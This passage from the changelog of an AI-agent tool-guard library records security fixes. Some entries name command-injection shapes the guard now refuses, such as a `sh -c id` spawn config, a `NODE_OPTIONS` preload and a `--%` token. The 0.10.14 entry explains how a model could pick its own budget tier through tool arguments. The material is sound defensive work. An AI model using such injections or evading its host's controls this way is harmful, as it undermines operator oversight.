  `argv` or `args`. A list `command` such as `["sh", "-c", "id"]`, a string `args`, and a
  config that named no program at all skipped the allowlist and were allowed, reported as
  an "allowlisted static command". An `env` that was not a mapping (a JSON string, a list
  of pairs) was never checked, so a `NODE_OPTIONS` preload sent that way went through.
  The program is now read from a string or a list in any of those fields. A spawn config
  whose program cannot be read is refused, and so is an `env` that is not a mapping. This
  is the guard behind the CVE-2026-42271 preset, which is on CISA's KEV list.

- **`StdioCommandInjectionGuard` never looked at a list `command` or a string `args`.**
  A metacharacter or a `--%` stop-parsing token (CVE-2026-19591) in either went unseen.
  MetaMCP's inspector proxy (CVE-2026-79538) takes `args` from its query string as one
  string. Both shapes are now checked; in a string, the stop-parsing and traversal checks
  look at its shell tokens rather than the whole line.

### Added

- **Triage for #249, #254 and #256.** CVE-2026-79538 (MetaMCP inspector proxy, no fixed
  release) gets a second-defence test: the stdio spawn config the proxy takes from its
  query string is refused by `McpSubprocessArgInjectionGuard`. CVE-2026-102911
  (pi-llm-wiki) is in scope and not refused yet. A `url` typed `SafeURL` refuses the
  published payload only because it is not an https URL, and admits the same payload
  inside one, because `SafeURL` checks where a URL points, not which characters it
  carries. Its four URL cases are strict `xfail`, deferred until 2026-11-02.
  CVE-2026-51996 (mcp-remote) is out of scope: the hash it names runs inside mcp-remote
  over its own launch URL, not over a tool argument.

### Fixed

- **The CVE catalog said every listed CVE was fixed upstream and blocked by a test, and
  the marketplace listing said every test passes.** With an unpatched CVE catalogued and
  a deferred one held as strict `xfail`, none of the three held for every row, so each now
  says where it does not.

- **The OWASP Agentic matrix went stale on 2026-10-01**, and `test_not_stale_on_ship_day`
  failed every build from the next day. It was re-verified against the code and a
  block-rate re-run, not re-dated.

## [0.10.20] - 2026-09-27

### Security

- **A generator tool ran outside the network airgap and streamed unmasked output.** A
  generator's body runs when it is iterated, after `@Airlock` has returned. Under
  `NetworkPolicy(allow_egress=False)` it could still open sockets, it ran without the
  call's context, and nothing it yielded was masked. Each step of a generator or async
  generator tool, and its cleanup when the stream is closed early, now runs inside the
  call's airgap and context, and each item it yields is sanitized as a returned value would
  be. Values sent in and the generator's return value pass through.

- **The audit log recorded argument values as given.** Only parameter names were checked,
  so an email address or API key passed in an ordinary argument was written as-is, in a
  file that lands in the working directory by default. Argument previews now go through the
  PII and secret masker before they are cut to length.

- **`get_default_backend()` fell back to running code with no isolation.** With no E2B key
  and no Docker daemon it returned `LocalBackend(allow_unsafe=True)`, with only a log
  warning. It now raises `SandboxNotAvailableError`; pass `allow_unsafe_local=True` to get
  that fallback on purpose.

### Fixed

- **An audit log that could not be created crashed decoration.** The log file is opened
  when `@Airlock` decorates a function, so the default config raised `PermissionError` at
  import from any unwritable working directory, a common container setup. The failure is
  now logged once as `audit_log_unavailable`, and nothing is recorded for that path.

### Added

- `AIRLOCK_AUDIT_LOG_PATH` sets the audit log file when no `audit_log_path` is given in
  code or TOML. The default stays `airlock_audit.json` in the working directory.

### Deprecated

- `max_output_tokens` (and `AIRLOCK_MAX_OUTPUT_TOKENS`), `audit_otel_enabled`,
  `audit_otel_endpoint`, `audit_include_args_hash`, `anomaly_config` and
  `require_done_receipt`, for removal in v1.0.0. Nothing has ever applied them. Setting one
  now emits a `FutureWarning`, which Python shows by default, in place of 0.10.19's
  `UserWarning`.

## [0.10.19] - 2026-09-26

### Fixed

- **A float session budget was never enforced.** `BudgetConfig` stored a float money limit
  as given, and the budget-warning check divided a `Decimal` by it, which raises TypeError.
  That happened after the limit comparison but before the call was recorded, so the error
  was logged and the record dropped: the session total never grew and the limit was never
  reached. Money limits given as an int, float or numeric string are now stored as
  `Decimal`, and a bool is refused.

- **Settings that nothing applies were accepted without a word.** `max_output_tokens`,
  `audit_otel_enabled`, `audit_otel_endpoint`, `audit_include_args_hash`, `anomaly_config`
  and `require_done_receipt` are stored but never read, and `require_done_receipt`'s comment
  said it switched on a fail-closed guard. Setting one to anything but its default now emits
  a `UserWarning` naming what to use instead, and the docstrings say so.

- **An `airlock.toml` with an `[airlock.credentials]` section failed to load.** `from_toml`
  passed the parsed scopes to the constructor under a name it does not take. They load into
  the new `AirlockConfig.credential_scopes`, for `MCPProxyConfig(tool_scopes=...)`.

- **Bare `@Airlock` failed with "takes 1 positional argument but 2 were given"**, while
  `__call__`'s docstring said it worked. The error now says to write `@Airlock()`, or to use
  `@airlock`, which works without parentheses.

- **Docstrings.** `get_recommended_mode`'s example gave `STRIP_SILENT` for "development"
  where it returns `STRIP_AND_LOG`; a comment in `config.py` said `E2B_API_KEY` beats a key
  given to the constructor, which is the other way round; `streaming.py` showed an
  `@Airlock(streaming=True)` argument that does not exist; the semconv page named an
  `AirlockConfig.otel_enabled` setting that does not exist.

- **The test suite wrote its audit log into the checkout.** A tool decorated with the default
  config writes `airlock_audit.json` in the working directory; `tests/conftest.py` now sends
  those records to a temporary file.

## [0.10.18] - 2026-09-26

### Fixed

- **A refused call on a FastMCP tool typed `-> dict` or `-> int` never reached the client as
  a refusal.** `MCPAirlock` returned the refusal text as the tool's result, which fails
  FastMCP's output-schema check: a `-> dict` tool gave the client a schema error, and on
  FastMCP 3.x and later a `-> int` tool made `fastmcp.Client` raise. A `-> str` tool passed
  the text on as a successful result. The refusal is now raised as FastMCP's `ToolError`,
  which FastMCP sends as an error result (`isError` true) with the same text, whatever the
  return type. Without FastMCP installed the text is still returned.

- **A refused async tool returned Airlock's raw response dict.** `MCPAirlock` gave every tool
  a sync wrapper, so its refusal check saw a coroutine. Async tools now get an async wrapper
  and the same `ToolError`.

- **A tool's own `{"success": False, ...}` result was turned into an error.** The refusal
  check looked at `success` alone; it now also requires Airlock's `"status": "blocked"`.

- **No progress notification was ever sent.** `report_progress=True`, which `secure_tool`
  turns on, called `ctx.report_progress()` without awaiting it and passed the message where
  FastMCP expects `total`, so every call left an unawaited coroutine behind. It now sends
  `(0, 100, "Starting <tool>...")` and `(100, 100, "Completed <tool>")` from async tools,
  and from sync tools on FastMCP 3.x and later, which run them in a worker thread. It finds
  the tool's `Context` whatever its parameter is called, not only `ctx`.

- **`MCPContextExtractor.extract_agent_id` returned the string `"None"`.** A FastMCP
  `Context` always has a `client_id` attribute, usually None. The first identifier that has
  a value is returned now, usually the session ID.

- **A rate-limit refusal always said to wait 60 seconds.** The limiter never reported when a
  token would be back, so the hint, and `on_rate_limit`'s second argument, was a flat 60
  whatever the limit: a `1/hour` tool was told to retry after a minute. The wait now comes
  from the bucket (3600 seconds for `1/hour`, 36 for `100/hour`), for `RedisRateLimit` too,
  through the new `RateLimit.seconds_until_available()`.

- **`docs/COMPATIBILITY.md`'s server example passed `sandbox_required=True` to the server
  factory's decorator**, which does not take it.

### Changed

- CI's `test` job installs the `[mcp]` extra. The tests that need FastMCP itself were skipped
  in CI until now; they run there on the newest FastMCP the pin allows. The MCP tests pass
  on FastMCP 2.14.7, 3.4.7 and 4.0.10.

## [0.10.17] - 2026-09-26

### Security

- **A tool running in a Modal sandbox could run code on the host.** `ModalBackend` unpickled
  the result envelope the sandbox printed. Code running in the sandbox controls that output:
  it could print an envelope of its own, or replace `cloudpickle.dumps` before the harness
  ran, and the host would load the pickle. The outcome now comes back as JSON, as it does from
  E2B and Docker, and nothing a sandbox prints is unpickled. A Modal result therefore arrives
  as JSON types: tuples as lists, anything else JSON cannot encode as its `str()`.
  `ModalBackend` shipped in 0.8.11.

- **A sandbox ran more than one call.** The E2B pool put a sandbox back after each call, a
  failed one included, so the next call, possibly another user's, ran next to whatever the
  last one left behind: files, module globals, a background thread. A sandbox is now killed
  after its call. The pool still hides the cold start for the sandboxes `warm_up()` creates;
  calls after those pay it.

- **A second config's E2B API key was ignored.** One process-wide pool took its API key,
  timeout and size from the first config that reached it, so a tool configured with another
  key ran in sandboxes created with the first one's. There is now one pool per API key,
  timeout and pool size. `E2BBackend.shutdown()` also shut down the default config's pool
  rather than its own.

- **The local fallback caught more than a failed import.** `sandbox=True` runs a tool
  in-process only when `agent_airlock.sandbox` cannot be imported and `sandbox_required` is
  False. The `except ImportError` wrapped the whole sandbox call, so an ImportError raised
  while the call ran took the same path. It now wraps the import alone.

### Fixed

- **`sandbox=True` on an `async def` tool returned `'<coroutine object ...>'`.** The payload
  called the function and never awaited it; `DockerBackend` ran its own copy of that payload,
  and `LocalBackend` returned the coroutine itself. The coroutine is now awaited on a new
  event loop, in a worker thread when a loop is already running, as one is in a Jupyter
  kernel, which is what E2B runs code in.

- **An expired sandbox was handed out.** A pooled sandbox past its `sandbox_timeout` went to
  the next call, which failed. The pool now resets a sandbox's lifetime as it hands it out,
  and kills and skips one that has already expired.

- **`execute_with_files` never returned a result.** It looked for markers the payload does
  not print and read E2B's list of output chunks as a string. It now reads the result the way
  `execute_in_sandbox` does. Its result path also unpickled sandbox output; the string bug
  kept that from being reached.

- **Every sandbox failure was answered as an internal error.** A missing E2B SDK, a sandbox
  that could not be created and a missing result all became
  `"AIRLOCK_BLOCK: Unexpected error in '<tool>'"` with `block_reason` `validation_error`. They
  are now `"AIRLOCK_BLOCK: '<tool>' could not run in its sandbox"` with `block_reason`
  `sandbox_error`, logged as `sandbox_failed`. A tool that raises inside the sandbox still gets
  exactly the answer it gets when it raises in-process, and the new
  `SandboxResult.tool_failed` tells the two cases apart.

- **A tool calling `sys.exit()` in the sandbox, or returning a value JSON cannot encode (a
  dict with tuple keys), sent back no result.** Both are now reported as the tool's error.

- **`LocalBackend.execute(..., timeout=)` raised a TypeError.** The parameter was named
  `_timeout`.

- **Docstrings and a hint.** Docstrings in `sandbox_backend.py` showed
  `AirlockConfig(sandbox_backend=...)`, a TypeError, since the decorator runs on E2B only.
  `get_default_backend()`'s said it returns None where it returns
  `LocalBackend(allow_unsafe=True)`, and core's said a missing E2B falls back to local
  execution. The digest-pin error suggested `docker pull --quiet`, which prints no digest.

### Changed

- `agent_airlock.sandbox.SandboxExecutionError`, a second class that nothing raised, is now
  the same class as `agent_airlock.SandboxExecutionError`. `SandboxUnavailableError` is now a
  `SandboxNotAvailableError`, and every sandbox exception is an `AirlockError`.

## [0.10.16] - 2026-09-26

### Security

- **Current OpenAI and Anthropic API keys were returned unmasked.** The API-key pattern
  allowed no `_` or `-` after `sk-`. OpenAI's project, service-account and admin keys
  (`sk-proj-`, `sk-svcacct-`, `sk-admin-`, the default format since 2024) passed through
  whole, and an Anthropic `sk-ant-` key was masked only up to its first `_`, leaving the rest
  of the key in the output. Both are now masked in full.

- **A private key's material was returned unmasked.** The rule matched the
  `-----BEGIN ... PRIVATE KEY-----` line alone, so the base64 key body under it reached the
  model. The whole PEM block is now masked, or, when the `END` line is missing, the header
  and the base64 lines after it.

- **Card numbers written with dashes or spaces were not masked.** Only contiguous digits
  matched, so `4111-1111-1111-1111` passed through. One consistent separator between the
  groups now matches.

- **`AIRLOCK_STRICT_MODE=false` downgraded `AIRLOCK_UNKNOWN_ARGS=block`.** The deprecated
  variable was applied second, so a deployment that set both stripped unknown arguments
  instead of refusing them. `AIRLOCK_UNKNOWN_ARGS` now wins, and a warning
  (`strict_mode_env_ignored`) says the legacy variable was ignored.

- **Strict validation did not reach inside a Pydantic model argument.** `validate_call`'s
  strict config covers the function's own parameters, but a model is validated with its own
  config, lax by default: `{"age": "30"}` for `age: int` was coerced and the call ran. An
  argument whose type holds a model, dataclass or TypedDict is now also validated with
  call-level `strict=True`, on the direct and the sandbox path, and the fix hint names the
  field's path (`'user.age' must be an integer, not str`). A tool whose model relied on
  coercion now gets a refusal instead.

### Fixed

- **An identity set around a call was checked but not recorded.** Since 0.10.13 the policy
  check falls back to a context set with `with AirlockContext(...)`, but the audit record, a
  policy resolver and `get_current_context()` inside the tool read the call's own context. A
  call with no identity of its own now takes the ambient context's agent id, session, roles
  and workspace.

## [0.10.15] - 2026-09-26

### Fixed

- **The docs described an API that does not exist, in 109 places.** A reader who copied an
  example got a `TypeError`, `ImportError` or `AttributeError`: `Airlock(unknown_args_mode=...)`
  on the docs home page, `AirlockConfig(masking_strategy=...)`, `from agent_airlock import
  secure_tool`, `SandboxPool(max_size=...)`, `Airlock(circuit_breaker=...)`,
  `SecurityPolicy.merge()`. Every Python example under `docs/` now uses API that exists and
  was run against the code; the API reference signatures were rebuilt from the real ones;
  shown outputs are the real ones, including masked values (`j***@example.com`, not
  `[EMAIL REDACTED]`) and refusal dicts. One example's sample key, `sk-1234567890`, was being
  masked as a phone number.

- **Statements the code contradicts were corrected as well**, where a user may be relying on
  them:
  - With `sandbox=True`, a call is refused when E2B is not available; it is not run locally.
    Pooled sandboxes are reused by later calls, so what one call leaves behind can be seen by
    the next.
  - Through FastMCP, FastMCP checks, and can coerce, the arguments before Airlock sees them;
    progress reporting sends nothing.
  - A Pydantic model parameter is validated with its own config, not Airlock's strict mode.
  - `@Airlock` does not mask what a generator yields; `StreamingAirlock` does.
  - `STRICT_POLICY` requires an agent identity rather than an allowlist, and
    `BUSINESS_HOURS_POLICY` restricts only `delete_*`, `drop_*` and `*_production`.
  - Several `AirlockConfig` fields, `max_output_tokens` among them, are stored but not read by
    `@Airlock`, and `AirlockConfig` reads only three `AIRLOCK_*` environment variables.
  - Unmeasured latency figures were removed or attributed to their source.

### Added

- **A gate for it:** `scripts/check_docs_api.py` (`make check-docs-api`, run in CI as
  `tests/test_docs_api_gate.py`). Every Python fence in the authored markdown and every
  script under `examples/` is parsed, and each name it imports from `agent_airlock` must
  resolve, take the keywords it is called with, and have the attributes used on it.

## [0.10.14] - 2026-09-26

### Security

- **A model could lower its own budget estimate, or pick its tier, through a tool
  argument.** `@Airlock` popped `_airlock_tier` and `_airlock_input_tokens` from the call's
  keyword arguments and read them as a router's tier and token count. They outranked the
  host's context tags and were taken before the ghost-argument check, so not even `BLOCK`
  mode refused them. In every framework that passes the model's arguments as keywords the
  model writes those, and a call the host had tagged as over the frontier cap ran once the
  model added `_airlock_input_tokens=1`. The same argument set the `run_input_tokens` figure
  on the amplification audit record.

  The tier, token count and model id are now read only from context metadata: the call's
  own context object, else `with AirlockContext(metadata={...})` around the call. The two
  names are ordinary arguments, stripped or refused in `BLOCK` mode like any other the tool
  does not declare, and a warning (`airlock_control_arguments_ignored`) names them when
  they arrive.

  **Migration:** a router that passed `_airlock_tier=` / `_airlock_input_tokens=` wraps the
  call instead: `with AirlockContext(metadata={"airlock_tier": "frontier", "input_tokens":
  n}): tool(...)`. `examples/model_tier_budget.py` shows both context routes.

### Changed

- The Claude Agent SDK adapter no longer refuses a model-sent `_airlock_*` key, or a schema
  that declares one, as 0.10.12 did. That refusal existed only because core read those
  names; they are now stripped like any other key the schema does not declare.

## [0.10.13] - 2026-09-26

### Security

- **`allowed_roles` was never enforced through `@Airlock`, and `require_agent_id` refused
  every call.** `@Airlock` called `SecurityPolicy.check(tool)` with no agent, and the role
  check was skipped when there was none, so a policy restricted to named roles let every
  caller through, anonymous ones included. `require_agent_id` refused every call however
  the caller identified itself, which made `STRICT_POLICY` and each preset that sets it
  refuse everything. The policy tests only ever called `check()` directly, with an agent,
  so neither showed.

  The call's identity is now read from its context object (the tool's first argument), else
  from the context a host set around the call with `with AirlockContext(agent_id=...,
  roles=[...])`, and passed to the check. A policy with `allowed_roles` refuses a call that
  carries no identity, since it holds no role.

### Fixed

- **The policy guide's examples raised.** Its Agent Identity section used
  `SecurityPolicy(allowed_agents=..., denied_agents=..., agent_rate_limits=...)` and
  `Airlock(agent_id=...)`, none of which exist. `RateLimit(calls=..., period_seconds=...)`,
  `TimeWindow(start=..., end=..., timezone=...)` and `SecurityPolicy.merge()` do not exist
  either, and time windows have no timezone support. `docs/guide/policy.md` now shows the
  real API (`RateLimit.parse(...).acquire()`, `TimeWindow.parse(...).is_within()`, a policy
  resolver) and how a call carries an identity.

## [0.10.12] - 2026-09-26

### Added

- **Claude Agent SDK tools can be guarded.** `wrap_tools(tools, policy=...)` in
  `integrations/anthropic_claude_agent_sdk.py` takes the `SdkMcpTool` objects that
  `claude_agent_sdk.tool` returns and gives back guarded copies to pass to
  `create_sdk_mcp_server`. `wrap_agent` now does the same for an `SdkMcpTool` among an
  object's `tools`, where it used to raise "exposes neither `forward` nor `__call__`" for
  every one. An SDK handler takes a single `args` dict, so it is fronted by a proxy whose
  keyword parameters come from the tool's `input_schema` (a type map, a `TypedDict` or a JSON
  schema), and the dict is spread into it. Ghost keys are stripped, each argument is strictly
  validated against the type the SDK advertises to the model, the policy applies under the
  tool's name, and what the handler returns is masked. A refusal reaches the model as an
  error result carrying Airlock's fix hints: returned as it was, the SDK would have read no
  `content` from it and reported an empty success.

  Verified end to end on claude-agent-sdk 0.2.160, through an MCP client session, including
  what the SDK's own schema check lets through: `3.0` for an integer, and a key the schema
  does not declare. A key that cannot be a Python parameter name (`from`, `file-path`) is
  refused when the tool is wrapped, and the other limits are listed in
  `docs/integrations/anthropic-claude-agent-sdk.md`.

  Every key an SDK handler receives comes from the model, so one starting with `_airlock_`
  is refused, in a call and in a schema. Airlock pops `_airlock_tier` and
  `_airlock_input_tokens` as a router's control values before it looks for ghost arguments,
  so a model sending one would have picked the budget tier its own call is checked against.

### Fixed

- **The Claude Agent SDK adapter's version check did not exist.** `SUPPORTED_SDK_VERSIONS`
  said `wrap_agent` warned on an SDK version outside it, but nothing compared against the
  tuple. Wrapping an SDK object on such a version now emits a `UserWarning`, as the CrewAI,
  PydanticAI and Google ADK adapters do, and 0.2.160 is added to the tuple.

## [0.10.11] - 2026-09-26

### Fixed

- **Only string results were ever masked, and every other result was reported as masked.**
  `_post_execution` ran `sanitize_output` on every result, but that serializes a dict or a
  list to JSON text, and the masked text was kept only `if isinstance(result, str)`. For any
  other result, which covers a dict and so most structured tools, the raw value was returned
  while the log said `output_sanitized`, the warning said "Masked N sensitive value(s)" and
  the audit record counted N. The record's `result_preview` is built from the returned value,
  so the raw data was also written into the audit log. The check is as old as the sanitizer
  (January). The flagship example in `docs/guide/sanitization.md` returns a dict and showed it
  masked, which it was not.

  A dict, list, tuple or set is now masked value by value by the new
  `sanitizer.sanitize_structured`, keeping its type and its keys; a namedtuple stays a
  namedtuple. Any other object, such as a Pydantic model or a dataclass, is returned as it
  is, because rebuilding it with masked fields could break its own invariants. What was
  detected in it is logged as `output_sensitive_data_unmasked`, and the warning says it was
  *not* masked; the audit record counts only what was actually masked.

- **A large structured result was reported as truncated when it was not.** Truncation was
  measured on the JSON text and never applied to a non-string result, but the warning "Output
  truncated from N to M characters" was emitted anyway. `max_output_chars` now applies to
  string results only, and says so.

### Changed

- A guarded tool that returns the shape Claude Agent SDK handlers use,
  `{"content": [...]}`, now has its output masked. The 0.10.9 note that async tools' output
  "is sanitized after they finish" was true for string results only until this release.

## [0.10.10] - 2026-09-26

### Fixed

- **CVE-2026-32211 had a regression test and no catalog row.** The module was named
  `test_azure_mcp_cve_2026_32211.py`, and `gen_cve_catalog.py` globs `test_cve_*.py`, so it
  never reached `docs/cves/index.md`. It is now `test_cve_2026_32211_azure_mcp_token_echo.py`,
  its header carries the parsed `Advisory:` / `NVD:` / `CVSS:` fields instead of a bulleted
  list the parser could not read, and the catalog is regenerated: 41 CVE-numbered modules,
  39 distinct CVEs. The marketplace listing had described every uncatalogued module as having
  "no CVE id of their own", which was false for this one. Sources:
  https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-32211 and
  https://nvd.nist.gov/vuln/detail/CVE-2026-32211.

- **A preset named a factory that does not exist.** `presets/ox-mcp-2026-04.yaml` carried
  `factory: manifest_only_mode`, which no preset defines. It only loaded because the entry was
  disabled; enabling it raised `PresetParseError`, and `docs/presets/yaml-format.md` told
  readers to opt in. Manifest-only launching needs a signing key and pre-registered manifests,
  so it is not a preset at all: the entry is replaced by a comment pointing at the code path.
  Every `factory:` in `presets/*.yaml` must now resolve, disabled entries included.

- **`marketplace.json` carried three stale numbers.** A feature bullet said "30 tests" while
  the gated proof point said 47. The test-count proof point said "3,749 tests passing at
  86.85%" while the badge said 4,624 at 87.51%. The sanitisation bullet said "12 PII / secret
  types" against 17 `SensitiveDataType` members. The proof-point count is now pinned to the
  README badge, feature bullets may not carry test or CVE counts, and the sanitisation numbers
  are read off the enums. The measured-coverage figure, which moves every release, is gone.

- **The AgentDojo figure said two suites and 84.4% in three places.**
  `scripts/generate_benchmark.py` (so `BENCHMARK.md`), `benchmarks/blockrate/report.py` (so
  `benchmarks/blockrate/RESULTS.md`) and `benchmarks/agentdojo/__init__.py` still said
  workspace + banking, 324/384 = 84.4%, weeks after the bench moved to all four suites:
  524/609 = 86.0%, reproduced exactly on 2026-09-08. `BENCHMARK.md` is regenerated, and only
  its AgentDojo section moved. `blockrate/RESULTS.md` is hand-edited rather than regenerated,
  because regenerating re-measures latency and would stamp that under its 2026-09-16 date.

- **`SECURITY.md` cited a superseded injection run.** It described the 2026-08-26 run
  (`codex` benign 1/36, p = 1.00). The 2026-09-20 re-run is a 0/144 null and weaker evidence,
  with `codex`'s bound at 13.8% because it finished only 52 of 72 cells. It now says so.

- **Benchmark dates disagreed with their own records.** `benchmarks/mcp_conformance/RESULTS.md`
  said "last run 2026-08-10" while its clean 2026-09-08 re-run (commit `c04d297`) had moved the
  README marker. `benchmarks/toolprivbench/README.md` said 2026-06-22 while its `## Re-runs`
  table records 2026-09-08. `benchmarks/vs_gateway/RESULTS.md` headlined 2026-08-17 above a
  recorded 2026-09-12 re-measure. Each now names its latest recorded run. The AgentDojo rows in
  the README and `docs/benchmarks/index.md` put one date on two halves: the free bound re-run
  on 2026-09-08 and the 45% → 10% model pass of 2026-08-08. The model pass now carries its own
  date, as the 2026-09-08 block in `benchmarks/agentdojo/RESULTS.md` said the README would.

- **Two docs pages linked out of the docs tree.** `docs/benchmarks/mcp-gateway-payload-gap.md`
  and `docs/benchmarks/vs-native-mcp-gateway.md` linked
  `../../benchmarks/vs_gateway/gateway_harness/`: live on GitHub, dead on the site.
  `check_links.py` resolved it from the repo root, and `mkdocs build --strict` logs a link to a
  directory only at INFO, so nothing failed. The links are absolute now, and `check_links.py`
  requires a `docs/` page's links to resolve from the page itself and stay inside `docs/`.

- **The #168 Together-routing regressions never ran in CI.** They sit in a module that
  `importorskip`s `agentdojo`, which no CI job installs. The routing they guard
  (`_infer`, `_is_auto_registerable`) imports nothing from `agentdojo`, so
  `tests/test_agentdojo_model_routing.py` pins it where CI runs.

- **`make help` omitted three targets**, `check-docs` and both registry-parity gates, while
  CLAUDE.md said it listed every one. `tests/test_makefile_help.py` pins the help to `.PHONY`
  and `.PHONY` to the rules the Makefile defines. `benchmarks/__init__.py` named a nonexistent
  `benchmark_policy` in `__all__` and a command that collects nothing; it now describes the
  package.

### Changed

- `SUPPORTED_CREWAI_VERSIONS` adds 1.15.22, verified on a real `Crew`, and
  `SUPPORTED_PYDANTIC_AI_VERSIONS` adds 2.31.1, verified by a real agent run, so neither warns
  on those versions. `CITATION.cff` cites 0.10.9.

## [0.10.9] - 2026-09-26

### Fixed

- **The PydanticAI adapter guarded nothing in a real agent run.** `wrap_agent` replaced
  `tool.function`, but an agent run calls `tool.function_schema.call`, which invokes the
  function captured when the `Tool` was built. On pydantic-ai 2.31.1, with the adapter
  applied under a deny-all policy, `agent.run_sync()` executed both a plain tool and a
  `RunContext` tool: no validation, no policy, no audit. The stub-based tests passed
  throughout because a stub has no `function_schema`, so they called the replaced
  attribute directly. `function_schema.function` now points at the guarded callable too,
  and the same run executes neither tool.

- **CrewAI `@tool` tools bypassed Airlock through `Tool.run` and `Tool.arun`.** The adapter
  wrapped `_run` first, and every CrewAI tool has one, but on a `Tool` built by `@tool` it
  is a `(*args, **kwargs)` pass-through to `func` that `Tool.run` and `Tool.arun` never
  call. On crewai 1.15.22 a deny-all policy did not stop `Tool.run`, and `Tool.arun` ran
  the tool body before raising. The adapter now wraps `func` when a tool has one, which
  covers `run`, `arun` and the structured-tool path an agent uses; `BaseTool` subclasses
  keep `_run`.

- **All three walkers handed Airlock a signature-less proxy.** `crewai`, `pydantic_ai` and
  `anthropic_claude_agent_sdk` re-tag each tool with its name so policy lists match it, and
  did so with a `(*args, **kwargs)` proxy. Airlock validates the signature it is handed, so
  strict validation had no parameter to check and ghost-argument detection saw a
  `**kwargs` that accepts everything: through all three, `echo(n: int)` ran with `n="5"`
  and an invented argument reached the tool. `google_adk` was unaffected, because it keeps
  the tool's signature. The proxy now lives in `integrations/_tool_proxy.py` and carries
  the tool's signature with annotations resolved as `validator.create_argument_validator`
  resolves them. PydanticAI's `RunContext` parameter is relaxed to `Any`, as `google_adk`
  relaxes ADK's `tool_context`.

- **Async tools skipped output sanitisation.** The same proxy was always a plain `def`, so
  an `async` tool got Airlock's sync wrapper. That wrapper audited success before the tool
  ran and returned the un-awaited coroutine, and the result the framework awaited never
  passed through sanitisation: an email address in an async tool's output came back
  unmasked. The proxy is now `async` exactly when the tool is.

- **The integration docs promised checks the adapters did not make.**
  `docs/integrations/pydantic-ai.md` and `docs/integrations/anthropic-claude-agent-sdk.md`
  listed ghost-argument stripping and strict validation, and both said denied tools raise
  `PolicyViolation`; a denied tool returns a blocked `AirlockResponse`. The Claude Agent SDK
  page also presented a "real SDK shape" that `claude-agent-sdk` does not have: its `@tool`
  returns an `SdkMcpTool` with an async `handler`, and `ClaudeAgentOptions.tools` holds tool
  names, so `wrap_agent` raises `AirlockError` on SDK objects (verified on 0.2.160). The
  pages now describe what is wrapped and what is not, note that PydanticAI and CrewAI
  coerce arguments with their own lax schemas before Airlock sees them, and drop version
  tuples and an extra pin that had drifted from the code. The Claude adapter's docstrings
  called its missing-extra error a `RuntimeError`; it is an `AirlockError`.

### Changed

- A walker now refuses, at wrap time, a tool whose arguments it cannot validate: a callable
  with no readable signature raises `AirlockError`, and a parameter annotated with a type
  that has no Pydantic schema raises Pydantic's `PydanticSchemaGenerationError`, as plain
  `@Airlock()` always has. Both used to wrap and then validate nothing.

- No CI job installs the three SDKs, so each regression test drives a stub that mirrors the
  real object's call path (`FunctionSchema.call`, CrewAI's `Tool.run`) rather than an
  `importorskip` test that would be skipped. Ten of the eleven new adapter tests fail
  against `0.10.8`; the eleventh pins a guard that leaves an unexpected `function_schema`
  alone.

## [0.10.8] - 2026-09-24

### Fixed

- **Three surfaces stated the version wrongly and `SECURITY.md` disagreed with itself.**
  The supported-versions table said fixes land only on the `0.8.x` line while the package
  shipped `0.10.8`, so a reporter on a supported version read it and concluded they were
  unsupported — and the same file four screens down described behaviour that shipped in
  `v0.10.6`. The table is now a rule ("the current minor line; everything below it is
  unsupported") that names the line once, where a guard reads it. `CITATION.cff` said
  `0.10.4`, four patch releases behind, and was referenced by nothing in `tests/`,
  `scripts/` or `.github/`; it now cites `0.10.7`, the newest version anyone can actually
  install. `SECURITY.md` also carried a second, unrelated `Last updated` footer date, which
  is removed: one file, one date. `tests/test_version_consistency.py` fails on each drift,
  and each check has a negative test that shows it failing.

- **Masking corrupted the text around every overlapping span.** Patterns are matched per
  entity type independently, so the same characters are routinely claimed twice:
  `+91-9876543210` is an `india_mobile` span at `(0, 14)` and a `phone` span at `(4, 14)`
  inside it. `detect_sensitive_data()` appended both and sorted by `start` with no overlap
  resolution, and `mask_sensitive_data()` then walked the list in reverse doing
  `result[:start] + masked + result[end:]` against a string it had already modified.

  Reverse order keeps *earlier* offsets valid, but both offsets of the span being applied
  are read against the mutated string, so any length change from a previous replacement
  shifted `end`. `mask_sensitive_data('+91-9876543210 is mine')` returned
  `'+91-XXXXX-210is mine'`, eating the space. Three spans corrupted further:
  `'call +91-XXXXX-210or 415***671, thanks'`.

  Both directions were wrong. A mask shorter than its span deleted following characters; a
  mask longer than its span duplicated them, so `a@4111111111111111.com` came back as
  `'***@4111111111111111.comcom'`. The damage always landed *outside* the masked region,
  which is why it went unnoticed: the secret still looked masked and the corruption was a
  character or two of ordinary prose beside it.

  Overlapping detections are now merged before masking, and the output is rebuilt in a
  single left-to-right pass with an accumulator. Every offset is read against the original,
  unmodified string, which removes the class rather than the instance. The same two
  defects existed on the workspace path in `sanitize_with_workspace_config()` and are fixed
  there too.

- **Merging by "keep the longest span" would have left sensitive data unmasked.** Worth
  recording because it was the obvious fix and it is wrong. Keeping the longest member is
  safe when one span contains the other, which is the common case, but real inputs also
  produce *partial* overlaps: `123-45-6789 4111-1111-1111-1111` yields `ssn` at `(0, 11)`
  and `aadhaar` at `(7, 21)`, neither containing the other. Keeping the longer one masks
  `(7, 21)` and leaves `123-45-` standing, turning a formatting bug into an unmasked SSN
  prefix. A fuzz over generated composites found 114 partial overlaps against 1,518
  containments, so this is routine rather than exotic.

  Each cluster of overlapping detections is therefore masked over its **union**, with the
  most protective strategy any member asked for, so a merge can never reveal more than the
  stricter member would have alone. The union also makes chains safe: if `A` overlaps `B`
  and `B` overlaps `C`, all three collapse into one fully masked region instead of leaving
  the outer halves of `A` and `C` exposed.

- **The `INDIA_MOBILE` pattern comment asserted the false premise that allowed this.** It
  read "so the two never match the same span (offset-based reverse-splice masking cannot
  corrupt)". The first half was true and the conclusion did not follow: distinct spans
  still *overlap*, and overlap was all the old masker needed. Corrected in place.

- **`test_mask_multiple_overlapping` covered nothing.** It used an email and a phone number
  sitting in different halves of the string, so they never overlapped. It passed against a
  masker that corrupted every overlapping span. It now uses a genuine overlap and asserts
  the exact output.

### Changed

- A returned detection now describes what was actually applied. Merged clusters report the
  longest member's `type`, carry `value` re-sliced to the union, and list every
  contributing type in `members` plus the folded-in ones in `absorbed`, so a match that was
  merged is still visible to an audit reader rather than vanishing from `detection_count`.

### Changed (documentation and benchmarks, 2026-09-20)

- **Re-ran the matched-pair multi-harness prompt-injection benchmark (2026-09-20), and the
  result got weaker.** The row was 25 days old and would have breached the 30-day release
  gate on 2026-09-25. Full `--trials 18` matrix, 144/144 cells, no exclusions.

